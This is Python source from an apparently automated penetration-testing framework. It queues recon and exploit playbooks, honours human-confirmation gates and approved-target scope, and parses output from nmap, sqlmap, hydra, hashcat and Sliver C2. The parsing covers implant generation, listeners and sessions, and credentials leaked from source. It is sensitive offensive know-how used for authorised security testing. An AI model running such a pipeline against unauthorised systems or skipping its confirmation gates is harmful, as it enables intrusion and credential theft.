def _step_gate(step: dict[str, Any], playbook: dict[str, Any]) -> str:
    raw = str(step.get("gate") or playbook.get("gate") or "auto").strip().lower()
    return raw


def _step_is_confirm_gated(step: dict[str, Any], playbook: dict[str, Any]) -> bool:
    gate = _step_gate(step, playbook)
    if gate in {"confirm", "human", "gated", "human_gate"}:
        return True
    # Mixed books: only steps that explicitly say confirm are gated; bare/auto run.
    if gate == "mixed":
        step_only = str(step.get("gate", "")).strip().lower()
        return step_only in {"confirm", "human", "gated", "human_gate"}
    return False


def reorder_playbook_queue(ids: Sequence[str]) -> list[str]:
    """Prefer full recon books before mixed/gated proposal books."""
    preferred = (
        "web_recon",
        "network_recon",
        "infra_checks",
        "web_vuln_gated",
        "web_exploit_gated",
        "web_offensive",
        "service_exploit_gated",
    )
    unique = [str(item).strip() for item in ids if str(item).strip()]
    seen: set[str] = set()
    ordered: list[str] = []
    for key in preferred:
        if key in unique and key not in seen:
            ordered.append(key)
            seen.add(key)
    for key in unique:
        if key not in seen:
            ordered.append(key)
            seen.add(key)
    return ordered


def next_playbook_auto_command(
    state: SessionState,
    playbooks: Sequence[dict[str, Any]],
    *,
    approved_targets: Iterable[str],
    policy_mode: str = "interactive",
) -> str | None:
    """Return the next allowlisted auto playbook command, or None if drained/gated.

    Walks the playbook queue (recon books first). Skips confirm-gated steps and
    confirm-only books so mixed playbooks still contribute their auto nmap etc.
    """
    approved = [str(item).strip() for item in approved_targets if str(item).strip()]
    if not playbooks:
        return None
    by_id = {str(item.get("id", "")): item for item in playbooks if isinstance(item, dict)}
    order = reorder_playbook_queue(
        list(state.playbook_queue) if state.playbook_queue else [str(item.get("id", "")) for item in playbooks]
    )
    if state.playbook_id and state.playbook_id not in order:
        order.insert(0, state.playbook_id)
    host = primary_assessment_target(approved)
    origin = primary_web_origin(approved)
    web_origin = resolve_playbook_web_origin(approved, state)
    focus_ports = scope_focus_ports(approved)
    port_frag = nmap_port_argv_fragment(
        state, extra_focus=focus_ports, approved_targets=approved
    )
    for playbook_id in order:
        playbook = by_id.get(playbook_id)
        if not playbook:
            continue
        book_gate = str(playbook.get("gate", "auto")).strip().lower()
        if book_gate in {"confirm", "human", "gated", "human_gate"}:
            continue
        remaining = playbook_remaining_steps(playbook, state, approved_targets=approved)
        for step in remaining:
            if not isinstance(step, dict):
                continue
            if _step_is_confirm_gated(step, playbook):
                continue
            example = str(step.get("example_command") or "").strip()
            if not example:
                continue
            needs_target = "TARGET" in example or "ORIGIN" in example
            if needs_target and not host and "ORIGIN" not in example:
                continue
            if "ORIGIN" in example and not web_origin:
                # Skip shallow gobuster / headers rather than emit ``http://https/``.
                continue
            if host and needs_target:
                binary = command_binary(example)
                # Prefer deep-path ORIGIN (Gruyere instance / WebGoat) for web FP.
                web_fp = (web_origin or origin or "").rstrip("/")
                if binary == "whatweb" and web_fp:
                    if re.search(r"https?://TARGET(?::\d+)?(?:/\S*)?", example):
                        example = re.sub(
                            r"https?://TARGET(?::\d+)?(?:/\S*)?",
                            web_fp,
                            example,
                            count=1,
                        )
                    else:
                        example = example.replace("TARGET", host)
                elif binary in {"blazar-headers", "curl"}:
                    if "ORIGIN" in example:
                        example = example.replace("ORIGIN", web_origin or "")
                    elif web_fp:
                        example = build_curl_headers(web_fp)
                    else:
                        continue
                elif binary == "dig":
                    example = build_dig_records(host)
                elif binary == "nmap" and (
                    "-p " in example or "--top-ports" in example or "-p-" in example
                ):
                    example = apply_nmap_port_fragment(example, port_frag)
                    example = example.replace("TARGET", host)
                    example = apply_nmap_timing(example, state)
                elif binary == "arp-scan":
                    example = build_arp_scan(approved)
                else:
                    if "ORIGIN" in example:
                        example = example.replace("ORIGIN", web_origin or "")
                    example = example.replace("TARGET", host)
                    if command_binary(example) == "nmap":
                        example = apply_nmap_timing(example, state)
            elif "ORIGIN" in example and web_origin:
                # Host missing but operator URL origin known (rare).
                example = example.replace("ORIGIN", web_origin)
            if "ORIGIN" in example or "TARGET" in example:
                continue
            # Refuse mangled scheme-as-host URLs if any path still produced one.
            if re.search(r"(?i)https?://https?(?:/|:|\s|$)", example):
                continue
            key = " ".join(example.split())
            if key in state.executed_commands:
                continue
            decision = policy_decision(example, mode=policy_mode, approved_targets=approved)
            if decision.allowed and not decision.requires_confirmation:
                return example
    return None


def mark_playbook_progress(playbook: dict[str, Any], state: SessionState, command: str) -> None:
    """Mark the first matching unsatisfied playbook step complete for this command.

    Only the first match advances so sequential steps sharing a tool (nmap/whatweb)
    are not all completed by a single execution.
    """
    if not command.strip():
        return
    binary = Path(command.strip().split()[0]).name.lower()
    cmd_lower = command.lower()
    cmd_compact = cmd_lower.replace(" ", "")
    for step in playbook.get("steps", []):
        if not isinstance(step, dict):
            continue
        step_id = str(step.get("id", "")).strip()
        if not step_id or step_id in state.completed_steps:
            continue
        hints = {str(tool).lower() for tool in step.get("tool_hints", [])}
        if binary not in hints:
            continue
        example = str(step.get("example_command", "")).lower()
        example_compact = example.replace(" ", "")
        # Scheme / port / path affinity for whatweb http vs https vs :8080/:8443 vs path probes.
        if binary == "whatweb":
            example_https = "https://" in example
            cmd_https = "https://" in cmd_lower
            if example_https != cmd_https:
                continue
            example_8080 = ":8080" in example
            cmd_8080 = ":8080" in cmd_lower
            if example_8080 != cmd_8080:
                continue
            example_8443 = ":8443" in example
            cmd_8443 = ":8443" in cmd_lower
            if example_8443 != cmd_8443:
                continue

            def _whatweb_url_path(text: str) -> str:
                match = re.search(r"https?://[^\s]+", text, re.IGNORECASE)
                if not match:
                    return "/"
                path = urlparse(match.group(0)).path or "/"
                return path if path.startswith("/") else f"/{path}"

            ex_path = _whatweb_url_path(example)
            cmd_path = _whatweb_url_path(cmd_lower)
            ex_root = ex_path in {"", "/"}
            cmd_root = cmd_path in {"", "/"}
            # Path-targeted whatweb must not complete host-root fingerprint steps.
            if ex_root != cmd_root:
                continue
            if not ex_root and ex_path.rstrip("/").lower() != cmd_path.rstrip("/").lower():
                continue
        # Version-scan affinity so ports-only nmap does not complete -sV steps.
        if binary == "nmap":
            example_sv = "-sv" in example_compact
            cmd_sv = "-sv" in cmd_compact
            if example_sv != cmd_sv:
                continue
        state.completed_steps.append(step_id)
        for tag in step.get("satisfies", []):
            tag_text = str(tag).strip().lower()
            # Port/TLS openness and proof-of-impact must come from real parsers,
            # never playbook placeholders (FAILED modules must not stamp sqli_dumped etc.).
            if (
                not tag_text
                or tag_text in _EVIDENCE_ONLY_FINDING_TAGS
                or tag_text in _PROOF_ONLY_FINDING_TAGS
            ):
                continue
            if tag_text not in _finding_tags(state):
                state.findings.append(
                    {"tag": tag_text, "source": command, "note": f"playbook step {step_id}"}
                )
        return


def ensure_asset(state: SessionState, host: str, *, kind: str = "host") -> None:
    name = (host or "").strip()
    if not name:
        return
    for item in state.assets:
        if str(item.get("name", "")).strip().lower() == name.lower():
            return
    state.assets.append({"name": name, "kind": kind})
    # Seed operator URL path / focus port so Stage 2 can prioritize early.
    parsed = parse_scope_token(name)
    path = parsed.get("path") or "/"
    if path not in {"", "/"} and parsed.get("scheme"):
        upsert_finding(
            state,
            tag="content_paths",
            source="scope",
            note=f"operator focus path: {path}",
        )
        if path_looks_like_login(path) or "login" in path.lower():
            upsert_finding(
                state,
                tag="login_candidate",
                source="scope",
                note=f"operator login-like path: {path}",
            )
    port = parsed.get("port") or ""
    if port == "6379":
        upsert_finding(
            state,
            tag="redis_service",
            source="scope",
            note=f"operator focus Redis port {port}",
        )


def update_session_from_result(
    state: SessionState,
    *,
    command: str,
    output: str,
    evidence_id: str,
    playbook: dict[str, Any] | None = None,
    playbooks: Sequence[dict[str, Any]] | None = None,
    approved_targets: Iterable[str] | None = None,
) -> None:
    """Fold one executed (or refused) observation into session findings."""
    command_key = " ".join(command.split())
    if command_key and command_key not in state.executed_commands:
        state.executed_commands.append(command_key)
    # N34: heartbeat circuit breaker from HTTP statuses in tool stdout.
    try:
        from blazar_core.circuit_breaker import observe_http_output

        observe_http_output(state, output or "", sleep=False)
    except Exception:  # noqa: BLE001 — fail-open
        pass
    # N6: count Stage-2 gated attempts for stuck-loop soft skip.
    low_cmd = command_key.lower()
    if any(
        tok in low_cmd
        for tok in (
            "blazar-attack",
            "blazar-probe",
            "sqlmap",
            "hydra",
            "nuclei",
            "zaproxy",
        )
    ):
        record_stage2_attempt(state, command=command_key)
    state.evidence_refs.append(
        {
            "id": evidence_id,
            "command": command_key,
            "excerpt": " ".join(redact_secrets(output or "").split())[:240],
            "inconclusive": output_is_inconclusive(output),
        }
    )
    for host in extract_named_targets(command):
        ensure_asset(state, host)
    binary = command_binary(command)
    # ``printf … | sliver-client`` pipelines report binary=printf — remap for parsers.
    if binary not in {"sliver-client", "sliver-server"} and _command_mentions_sliver(command):
        binary = (
            "sliver-server"
            if "sliver-server" in (command or "").lower()
            else "sliver-client"
        )
    lowered_out = (output or "").lower()
    conclusive = not output_is_inconclusive(output) and "[not executed]" not in lowered_out
    if binary in {"dig", "host"} and conclusive:
        summary = _parse_dig_records_summary(output)
        ips = _parse_dig_ips(output)
        note = summary if summary else ("A/AAAA → " + ", ".join(ips) if ips else "dns lookup evidence")
        upsert_finding(state, tag="dns", source=evidence_id, note=note)
        upsert_finding(state, tag="dns_records", source=evidence_id, note=note)
        for ip in ips[:3]:
            ensure_asset(state, ip, kind="ip")
    elif binary in {"dig", "host"} and not conclusive:
        upsert_finding(
            state,
            tag="dns_failed",
            source=evidence_id,
            note="DNS lookup empty or inconclusive — host may be unreachable",
        )
    elif binary == "blazar-headers":
        # Dual-scheme: HTTPS empty/timeout must NOT kill an HTTP-OK host (testasp).
        # Parse blocks first — overall stdout can look "inconclusive" when one scheme
        # emits "[!] Tool returned no output" even though the other returned status=200.
        http_note, sec_note, any_ok = _parse_blazar_dual_scheme_headers(output)
        if any_ok and http_note and not _note_looks_failed_or_empty(http_note):
            # Clear prior false http_unreachable (e.g. HTTPS-empty dual-scheme FP).
            state.findings = [
                i
                for i in state.findings
                if str(i.get("tag", "")).lower() != "http_unreachable"
            ]
            upsert_finding(state, tag="http_headers", source=evidence_id, note=http_note)
            upsert_finding(state, tag="security_headers", source=evidence_id, note=sec_note)
            _maybe_record_tor_edge_acl(
                state,
                evidence_id=evidence_id,
                output=output or http_note,
                command=command,
            )
            # N9.3: cookie-name bannerless stack hints (fingerprint ≠ Access).
            try:
                from blazar_core.cve_chain import (
                    bannerless_stack_signals,
                    stamp_bannerless_fingerprint,
                )

                stacks = bannerless_stack_signals(headers_blob=http_note or "")
                if stacks:
                    stamp_bannerless_fingerprint(
                        state,
                        stacks=stacks,
                        upsert_finding_fn=upsert_finding,
                        source=evidence_id,
                    )
            except Exception:  # noqa: BLE001
                pass
            # N12.1/N12.4: passive WAF detect + referenced bucket extract (≠ Access).
            try:
                from blazar_core.waf_evasion import stamp_waf_detected
                from blazar_core.cloud_bucket import (
                    extract_bucket_refs,
                    stamp_bucket_findings,
                )

                stamp_waf_detected(
                    state,
                    headers_blob=f"{http_note}\n{output or ''}",
                    body="",
                    status=0,
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
                refs = extract_bucket_refs(
                    [http_note or "", output or "", sec_note or ""],
                    limit=8,
                )
                if refs:
                    stamp_bucket_findings(
                        state,
                        refs,
                        source=evidence_id,
                        upsert_finding_fn=upsert_finding,
                    )
            except Exception:  # noqa: BLE001
                pass
            # N13: passive deser magic / proxy smuggle / cache surface (≠ Access).
            try:
                from blazar_core.deserialization import stamp_deserialization_signal
                from blazar_core.smuggling import stamp_smuggling_signal
                from blazar_core.cache_attacks import stamp_cache_candidate

                hdr_blob = f"{http_note}\n{output or ''}\n{sec_note or ''}"
                stamp_deserialization_signal(
                    state,
                    blob=hdr_blob,
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
                stamp_smuggling_signal(
                    state,
                    headers_blob=hdr_blob,
                    body="",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
                stamp_cache_candidate(
                    state,
                    headers_blob=hdr_blob,
                    body="",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N56: PHP2Shell version-gate from X-Powered-By / Server (≠ Access).
            try:
                from blazar_core.php2shell import maybe_stamp_php2shell_candidate

                maybe_stamp_php2shell_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N61: DefaultCreds fingerprint → login_candidate (defaults≠Access).
            try:
                from blazar_core.default_creds import maybe_stamp_default_creds_candidate

                maybe_stamp_default_creds_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                    merge_content_paths_fn=merge_content_paths,
                )
            except Exception:  # noqa: BLE001
                pass
            # N63: PeiQi/Goby selective CVE candidate (fingerprint≠Access).
            try:
                from blazar_core.peiqi_goby_cve import maybe_stamp_peiqi_goby_candidate

                maybe_stamp_peiqi_goby_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N67: CISA KEV candidate (KEV/fingerprint≠Access).
            try:
                from blazar_core.kev_feed import maybe_stamp_kev_candidate

                maybe_stamp_kev_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N72: trusted CVE intel stamp (intel≠Access; fast retest later).
            try:
                from blazar_core.cve_intel import (
                    maybe_stamp_cve_intel_from_fingerprint,
                )

                maybe_stamp_cve_intel_from_fingerprint(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N64: Node/Express/Next stack → proto/SSRF/deser deepen (≠Access).
            try:
                from blazar_core.nodejs_recipes import (
                    maybe_stamp_nodejs_stack_candidate,
                )

                maybe_stamp_nodejs_stack_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                    merge_content_paths_fn=merge_content_paths,
                )
            except Exception:  # noqa: BLE001
                pass
            maybe_stamp_web_surface_gates(state)
        else:
            upsert_finding(
                state,
                tag="http_unreachable",
                source=evidence_id,
                note=(
                    "HTTP(S) header probe returned no usable response on either scheme"
                    if conclusive
                    else "HTTP(S) header probe empty/inconclusive — target unreachable?"
                ),
            )
    elif binary == "blazar-surface":
        from blazar_core.surface_dig import parse_blazar_surface_output
        from blazar_core.cve_chain import (
            bannerless_stack_signals,
            stamp_bannerless_fingerprint,
        )

        parts = (command or "").split()
        soft404_mode = len(parts) > 2 and parts[1].lower() == "soft404"
        source_leak_mode = len(parts) > 2 and parts[1].lower() in {
            "source_leak",
            "source-leak",
        }
        origin = ""
        if (soft404_mode or source_leak_mode) and len(parts) > 2:
            origin = parts[2].strip()
        elif len(parts) > 1:
            origin = parts[1].strip()
        if not origin.lower().startswith(("http://", "https://")):
            origin = (
                primary_web_origin(
                    getattr(state, "approved_targets", None) or []
                )
                or origin
            )
        if soft404_mode or "[soft404:calibrated]" in (output or ""):
            upsert_finding(
                state,
                tag="soft404_calibrated",
                source=evidence_id,
                note=(output or "")[:360],
            )
            upsert_finding(
                state,
                tag="soft404_baseline_done",
                source=evidence_id,
                note="N9 soft-404 baselines recorded (filter deep enum 200 soft-404s)",
            )
            # N31: soft404-differential / survivor paths reset stuck + seed matrix.
            try:
                from blazar_core.coverage_matrix import (
                    notify_soft404_differential_paths,
                )

                new_paths: list[str] = []
                for m in re.finditer(
                    r"\[(?:soft404:survivor|soft404:differential|path)\]\s*"
                    r"(/[\w./%-]+)",
                    output or "",
                    flags=re.I,
                ):
                    new_paths.append(m.group(1))
                # Also mine content_paths-style tokens after calibration.
                for m in re.finditer(
                    r"(?i)survivor(?:_path)?[=:\s]+(/[\w./%-]+)",
                    output or "",
                ):
                    new_paths.append(m.group(1))
                if new_paths:
                    notify_soft404_differential_paths(state, new_paths)
                    flush_shadow_skips(state)
            except Exception:  # noqa: BLE001
                pass
        elif source_leak_mode or "[source_leak:done]" in (output or ""):
            from blazar_core.source_leak import stamp_source_leak, source_leak_extract

            text = output or ""
            if "[tag:git_exposed]" in text or ".git/" in text:
                upsert_finding(
                    state,
                    tag="git_exposed",
                    source=evidence_id,
                    note="source leak: .git artifact evidenced",
                )
            if "[tag:sourcemap_exposed]" in text or ".js.map" in text:
                upsert_finding(
                    state,
                    tag="sourcemap_exposed",
                    source=evidence_id,
                    note="source leak: js.map evidenced",
                )
            for m in re.finditer(
                r"\[proven_credentials\]\s+(login=\S+\s+password=\S+)",
                text,
            ):
                cred = m.group(1)
                note = f"proven_credentials from source leak: {cred}"
                upsert_finding(
                    state,
                    tag="proven_credentials",
                    source=evidence_id,
                    note=note[:400],
                )
                _record_access_proof(state, source=evidence_id, note=note[:400])
            for m in re.finditer(r"\[secret\]\s+([^\n]+)", text):
                upsert_finding(
                    state,
                    tag="secret_material",
                    source=evidence_id,
                    note=f"source leak secret: {m.group(1).strip()}"[:400],
                )
            # Also accept raw artifact bodies embedded in output.
            for blob_m in re.finditer(
                r"\[source_leak\] path=(\S+) kind=(\S+)\n([\s\S]*?)(?=\[source_leak\]|\[source_leak:done\]|$)",
                text,
            ):
                _ = blob_m  # path/kind already summarized above
            _ = (stamp_source_leak, source_leak_extract)  # available for tests/API
            upsert_finding(
                state,
                tag="source_leak_done",
                source=evidence_id,
                note="N10 source_leak_extract completed (.git / .js.map)",
            )
        else:
            parse_blazar_surface_output(
                state,
                output=output or "",
                origin=origin or "https://localhost/",
                upsert_finding_fn=upsert_finding,
                merge_content_paths_fn=merge_content_paths,
                approved_targets=None,
            )
            upsert_finding(
                state,
                tag="surface_dig_done",
                source=evidence_id,
                note="N9 capped surface dig (robots/sitemap/body/JS/schema)",
            )
            # Error-page / body bannerless hints from surface dig stdout.
            try:
                stacks = bannerless_stack_signals(
                    body_blob=output or "", headers_blob=""
                )
                if stacks:
                    stamp_bannerless_fingerprint(
                        state,
                        stacks=stacks,
                        upsert_finding_fn=upsert_finding,
                        source=evidence_id,
                    )
            except Exception:  # noqa: BLE001
                pass
            try:
                from blazar_core.param_harvest import harvest_session_findings

                harvest_session_findings(state, upsert_finding_fn=upsert_finding)
            except Exception:  # noqa: BLE001
                pass
    elif binary == "curl" and (
        # N43: Censys API curl twin or GHDB-lite probe — not header fetch.
        "blazar-ghdb-lite" in (command or "")
        or "search.censys.io" in (command or "").lower()
    ):
        try:
            from blazar_core.parrot_tools import (
                apply_ghdb_probe_output,
                command_is_censys_curl,
                command_is_ghdb_probe,
                stamp_censys_intel,
            )

            if command_is_ghdb_probe(command or ""):
                scope_host = ""
                try:
                    origin = primary_web_origin(
                        getattr(state, "approved_targets", None)
                        or getattr(state, "targets", None)
                        or []
                    )
                    if origin:
                        scope_host = (urlparse(origin).hostname or "").lower()
                except Exception:  # noqa: BLE001
                    scope_host = ""
                apply_ghdb_probe_output(
                    state,
                    output or "",
                    source=evidence_id,
                    scope_host=scope_host,
                    upsert_finding_fn=upsert_finding,
                    merge_content_paths_fn=merge_content_paths,
                )
            elif command_is_censys_curl(command or ""):
                stamp_censys_intel(
                    state,
                    output or "",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
        except Exception:  # noqa: BLE001 — fail-open parse
            pass
    elif binary == "python3" and (
        "fofa.info" in (command or "").lower() or "qbase64" in (command or "").lower()
    ):
        # N70 FOFA twin (python3 urllib query; intel≠Access).
        try:
            from blazar_core.parrot_tools import (
                command_is_fofa_query,
                stamp_fofa_intel,
            )

            if command_is_fofa_query(command or ""):
                stamp_fofa_intel(
                    state,
                    output or "",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
        except Exception:  # noqa: BLE001
            pass
    elif binary == "curl" and conclusive:
        http_note, sec_note = _parse_http_headers_note(output)
        any_ok = bool(http_note) and not _note_looks_failed_or_empty(http_note)
        # Do not treat "Tool returned no output" placeholders as real headers.
        if not any_ok or _note_looks_failed_or_empty(http_note):
            upsert_finding(
                state,
                tag="http_unreachable",
                source=evidence_id,
                note="HTTP(S) header probe returned no usable response",
            )
        else:
            upsert_finding(state, tag="http_headers", source=evidence_id, note=http_note)
            upsert_finding(state, tag="security_headers", source=evidence_id, note=sec_note)
            _maybe_record_tor_edge_acl(
                state,
                evidence_id=evidence_id,
                output=output or http_note,
                command=command,
            )
            # N56: PHP2Shell version-gate from curl -sI (≠ Access).
            try:
                from blazar_core.php2shell import maybe_stamp_php2shell_candidate

                maybe_stamp_php2shell_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N61: DefaultCreds fingerprint → login_candidate (defaults≠Access).
            try:
                from blazar_core.default_creds import maybe_stamp_default_creds_candidate

                maybe_stamp_default_creds_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                    merge_content_paths_fn=merge_content_paths,
                )
            except Exception:  # noqa: BLE001
                pass
            # N63: PeiQi/Goby selective CVE candidate (fingerprint≠Access).
            try:
                from blazar_core.peiqi_goby_cve import maybe_stamp_peiqi_goby_candidate

                maybe_stamp_peiqi_goby_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N67: CISA KEV candidate (KEV/fingerprint≠Access).
            try:
                from blazar_core.kev_feed import maybe_stamp_kev_candidate

                maybe_stamp_kev_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N72: trusted CVE intel stamp (intel≠Access; fast retest later).
            try:
                from blazar_core.cve_intel import (
                    maybe_stamp_cve_intel_from_fingerprint,
                )

                maybe_stamp_cve_intel_from_fingerprint(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                )
            except Exception:  # noqa: BLE001
                pass
            # N64: Node/Express/Next stack → proto/SSRF/deser deepen (≠Access).
            try:
                from blazar_core.nodejs_recipes import (
                    maybe_stamp_nodejs_stack_candidate,
                )

                maybe_stamp_nodejs_stack_candidate(
                    state,
                    output=f"{http_note}\n{output or ''}",
                    source=evidence_id,
                    upsert_finding_fn=upsert_finding,
                    merge_content_paths_fn=merge_content_paths,
                )
            except Exception:  # noqa: BLE001
                pass
            maybe_stamp_web_surface_gates(state)
    elif binary == "curl" and not conclusive:
        upsert_finding(
            state,
            tag="http_unreachable",
            source=evidence_id,
            note="HTTP(S) header probe empty/inconclusive — target unreachable?",
        )
    elif binary == "whois" and conclusive:
        state.findings.append({"tag": "whois", "source": evidence_id, "note": _parse_whois_note(output)})
    elif binary == "whois" and (
        "temporary failure in name resolution" in lowered_out
        or "failed to resolve" in lowered_out
    ):
        upsert_finding(
            state,
            tag="dns_failed",
            source=evidence_id,
            note="whois DNS resolution failed — network/DNS likely broken",
        )
    elif binary == "arp-scan" and conclusive:
        hosts = _parse_arp_scan_hosts(output)
        # N15: discovery is lateral_signal (≠ Access); keep lan_hosts for R4.
        try:
            from blazar_core.lateral import stamp_lateral_signal

            stamp_lateral_signal(
                state,
                hosts=hosts,
                note="arp-scan" if hosts else "arp-scan empty",
                source=evidence_id,
                upsert_finding_fn=upsert_finding,
            )
        except Exception:  # noqa: BLE001 — legacy fallback
            if hosts:
                summary = ", ".join(
                    f"{h['ip']} ({h['mac']}"
                    + (f" {h['vendor']}" if h.get("vendor") else "")
                    + ")"
                    for h in hosts[:24]
                )
                upsert_finding(
                    state,
                    tag="lan_hosts",
                    source=evidence_id,
                    note=f"LAN hosts ({len(hosts)}): {summary}",
                )
                for h in hosts[:16]:
                    upsert_finding(
                        state,
                        tag="lateral_candidate",
                        source=evidence_id,
                        note=f"discovered LAN host {h['ip']} mac={h['mac']}",
                    )
            else:
                upsert_finding(
                    state,
                    tag="lan_hosts",
                    source=evidence_id,
                    note="arp-scan completed with no host rows parsed",
                )
    elif binary == "hashcat":
        upsert_finding(
            state,
            tag="hashcat_offline_done",
            source=evidence_id,
            note="offline hashcat completed",
        )
        cracked = _parse_hashcat_cracked_line(output or "")
        if cracked:
            upsert_finding(
                state,
                tag="hashcat_cracked",
                source=evidence_id,
                note="cracked: " + "; ".join(cracked[:4])[:240],
            )
            _record_access_proof(
                state,
                source=evidence_id,
                note="Offline hashcat cracked secret(s): " + "; ".join(cracked[:2])[:200],
                signal_only=False,
            )
        elif conclusive:
            upsert_finding(
                state,
                tag="hashcat_offline_negative",
                source=evidence_id,
                note="hashcat finished without cracked plaintext in output",
            )
    elif binary in {
        "subfinder",
        "amass",
        "httpx",
        "ffuf",
        "arjun",
        "dalfox",
        "shodan",
        "censys",
        "masscan",
        "john",
        "netexec",
        "crackmapexec",
        "bloodhound",
        "bloodhound-python",
        "chisel",
        "ligolo-proxy",
        "ligolo-agent",
        "ligolo-ng",
        # N42 historical URL + ASN
        "gau",
        "waybackurls",
        "waymore",
        "metabigor",
    }:
        try:
            from blazar_core.parrot_tools import apply_parrot_tool_output

            apply_parrot_tool_output(
                state,
                binary=binary,
                output=output or "",
                conclusive=conclusive,
                source=evidence_id,
                upsert_finding_fn=upsert_finding,
            )
        except Exception:  # noqa: BLE001 — fail-open parse
            pass
    elif binary == "echo" and "blazar-ghdb-lite" in (command or ""):
        # N43 GHDB-lite echo seed (no HTTP) after CONFIRM.
        try:
            from blazar_core.parrot_tools import apply_ghdb_probe_output

            scope_host = ""
            try:
                origin = primary_web_origin(
                    getattr(state, "approved_targets", None)
                    or getattr(state, "targets", None)
                    or []
                )
                if origin:
                    scope_host = (urlparse(origin).hostname or "").lower()
            except Exception:  # noqa: BLE001
                scope_host = ""
            apply_ghdb_probe_output(
                state,
                output or "",
                source=evidence_id,
                scope_host=scope_host,
                upsert_finding_fn=upsert_finding,
                merge_content_paths_fn=merge_content_paths,
            )
        except Exception:  # noqa: BLE001 — fail-open parse
            pass
    elif binary in {"sliver-client", "sliver-server"}:
        upsert_finding(
            state,
            tag="sliver_ran",
            source=evidence_id,
            note=f"{binary} command completed",
        )
        cmd_low = (command or "").lower()
        out = output or ""
        if binary == "sliver-server" and "daemon" in cmd_low and conclusive:
            upsert_finding(
                state,
                tag="sliver_daemon_ok",
                source=evidence_id,
                note="sliver-server daemon started/forced",
            )
        if binary == "sliver-server" and "operator" in cmd_low and conclusive:
            upsert_finding(
                state,
                tag="sliver_operator_cfg",
                source=evidence_id,
                note="sliver operator config generated",
            )
        if "mtls" in cmd_low and conclusive:
            upsert_finding(
                state,
                tag="sliver_listener",
                source=evidence_id,
                note="sliver mTLS listener requested",
            )
        if "generate" in cmd_low and conclusive:
            path = _parse_sliver_implant_path(out, command)
            upsert_finding(
                state,
                tag="sliver_implant",
                source=evidence_id,
                note=f"implant generated path={path}",
            )
        if re.search(r"(?i)\bsessions\b", cmd_low) or "session" in out.lower():
            sessions = _parse_sliver_sessions(out)
            if sessions or re.search(
                r"(?i)(?:active\s+session|session\s+\d+|beacon)", out
            ):
                upsert_finding(
                    state,
                    tag="sliver_session",
                    source=evidence_id,
                    note="sessions: " + (", ".join(sessions[:6]) if sessions else "callback evidenced"),
                )
                _record_access_proof(
                    state,
                    source=evidence_id,
                    note="Sliver C2 session/callback evidenced",
                    signal_only=False,
                )
            elif conclusive:
                upsert_finding(
                    state,
                    tag="sliver_sessions_empty",
                    source=evidence_id,
                    note="sliver sessions listed with no active callback yet",
                )
    elif binary == "python3" and "http.server" in (command or "") and conclusive:
        upsert_finding(
            state,
            tag="sliver_http_serve",
            source=evidence_id,
            note="python http.server hosting implant directory",
        )
    elif binary == "msfconsole":
        # Legacy MSF still gated; prefer Sliver. Stamp generic signal only.
        upsert_finding(
            state,
            tag="msf_ran",
            source=evidence_id,
            note="msfconsole ran (prefer `use sliver` for C2)",
        )
    elif binary == "nmap":
        if (
            "failed to resolve" in lowered_out
            or "no targets were specified" in lowered_out
            or ("0 hosts up" in lowered_out and "0 ip addresses" in lowered_out)
        ):
            upsert_finding(
                state,
                tag="dns_failed",
                source=evidence_id,
                note="nmap could not resolve/reach target — DNS or network failure",
            )
        ports = _parse_nmap_ports(output)
        open_ports = _parse_nmap_open_ports(output)
        # Only claim openness from parsed STATE == open (not open|filtered / filtered).
        if open_ports:
            note, is_noise = summarize_open_ports_note(open_ports)
            upsert_finding(state, tag="open_ports", source=evidence_id, note=note)
            upsert_finding(state, tag="ports", source=evidence_id, note=note)
            if is_noise:
                upsert_finding(
                    state,
                    tag="port_scan_noise",
                    source=evidence_id,
                    note=(
                        f"{len(open_ports)} open ports reported — treating as tarpit/noise; "
                        "prefer operator focus ports + common set for Stage 2"
                    ),
                )
            # For alt-port tags, use high-value subset when noisy.
            ports_for_tags = (
                [
                    p
                    for p in open_ports
                    if p.split("/", 1)[0] in _HIGH_VALUE_SERVICE_PORTS
                ]
                if is_noise
                else open_ports
            )
            tls_open = [
                p
                for p in ports_for_tags
                if p.split("/", 1)[0] in {"443", "8443"}
                or "ssl/" in p.lower()
                or "/https" in p.lower()
            ]
            if tls_open:
                upsert_finding(
                    state,
                    tag="tls_ports",
                    source=evidence_id,
                    note=f"tls-capable ports open: {', '.join(tls_open)}",
                )
            tls_alt = [
                p for p in ports_for_tags if p.split("/", 1)[0] in _TLS_ALT_PORTS
            ]
            if tls_alt:
                upsert_finding(
                    state,
                    tag="tls_alt_ports",
